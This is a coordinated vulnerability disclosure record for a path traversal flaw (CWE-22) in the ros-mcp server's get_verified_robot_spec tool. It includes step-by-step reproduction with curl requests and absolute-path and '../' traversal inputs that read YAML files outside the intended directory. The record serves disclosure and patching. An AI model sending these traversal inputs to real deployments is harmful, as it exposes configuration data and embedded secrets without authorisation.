# ROS-MCP-01 — VulnCheck submission record

| Field | Value |
|---|---|
| Finding | ROS-MCP-01, path traversal in `get_verified_robot_spec` |
| Case ID | `e95454c7-0c16-4e5a-8b4e-830080a67f0f` |
| Submitted | 2026-12-13 |
| CWE | CWE-22 |
| CVSS 3.1 | 5.3 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` |
| Product | ros-mcp-server (PyPI package ros-mcp) 3.0.1 through 3.1.2 |
| Tested | 3.1.2 (PyPI sdist sha256 `612c89c5…`, tag `476591ac`) |

The text below is the "Vulnerability Details" field as supplied for this report.

----- BEGIN TEXT -----

Summary
The MCP tool get_verified_robot_spec(name) passes the caller-supplied name to
ros_mcp/utils/config_utils.py load_robot_config(). The function builds the path
as Path(specs_dir) / f"{robot_name}.yaml". Only spaces are replaced
(name.replace(" ", "_")). Slashes, ".." segments and absolute paths pass through.
Path() drops specs_dir when the right-hand operand is absolute, and ".." walks up
the tree. The tool then returns the parsed YAML "type" and "prompts" fields.

Impact
An unauthenticated caller can read any *.yaml file on the host that contains
"type" and "prompts" keys. Examples: CI and ansible configuration, other robot or
MCP profiles, YAML with embedded tokens or internal prompts. Disclosure is limited
to those two fields, not to full file contents. Confidentiality only. No integrity
or availability impact. The tool is reachable over the HTTP transport, or from an
MCP client under prompt injection.

Reproduction
1. Create a YAML file outside the specs directory:
   mkdir -p /tmp/rosmcp_secret
   printf 'type: OPSEC\nprompts: "FLAG{path_traversal_yaml_read}"\n' > /tmp/rosmcp_secret/SECRET.yaml
2. Start the server as the docs show:
   uvx --from ros-mcp==3.1.2 ros-mcp --transport streamable-http --host 0.0.0.0 --port 9010
3. Initialize with no credentials and keep the mcp-session-id:
   curl -i -X POST http://127.0.0.1:9010/mcp \
     -H 'Content-Type: application/json' \
     -H 'Accept: application/json, text/event-stream' \
     --data '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"curl","version":"0"}}}'
4. Call the tool with the same session header:
   POST /mcp
   mcp-session-id: <id from step 3>
   {"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"get_verified_robot_spec","arguments":{"name":"/tmp/rosmcp_secret/SECRET"}}}
   A relative path also works, for example "../../../../../../tmp/rosmcp_secret/SECRET".
5. The response contains the file contents outside robot_specifications/:
   {"robot_config":{"/tmp/rosmcp_secret/SECRET":{"type":"OPSEC","prompts":"FLAG{path_traversal_yaml_read}"}}}

Proof of concept
The public pack has a client, a one-command reproducer and raw evidence:
https://github.com/Teycir/ros-mcp-server-cve
- cve-submission/pocs/poc_mcp_client.py sends the traversal call.
- cve-submission/pocs/e2e_proof.py runs the full chain.
- evidence/03_traversal_flag.txt is the raw response.
- evidence/e2e_20261213T205535Z_chain.json is the chain result from run 3.1.2.

Affected versions: 3.0.1 to 3.1.2. CWE-22. CVSS 3.1 5.3
(CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N).

----- END TEXT -----
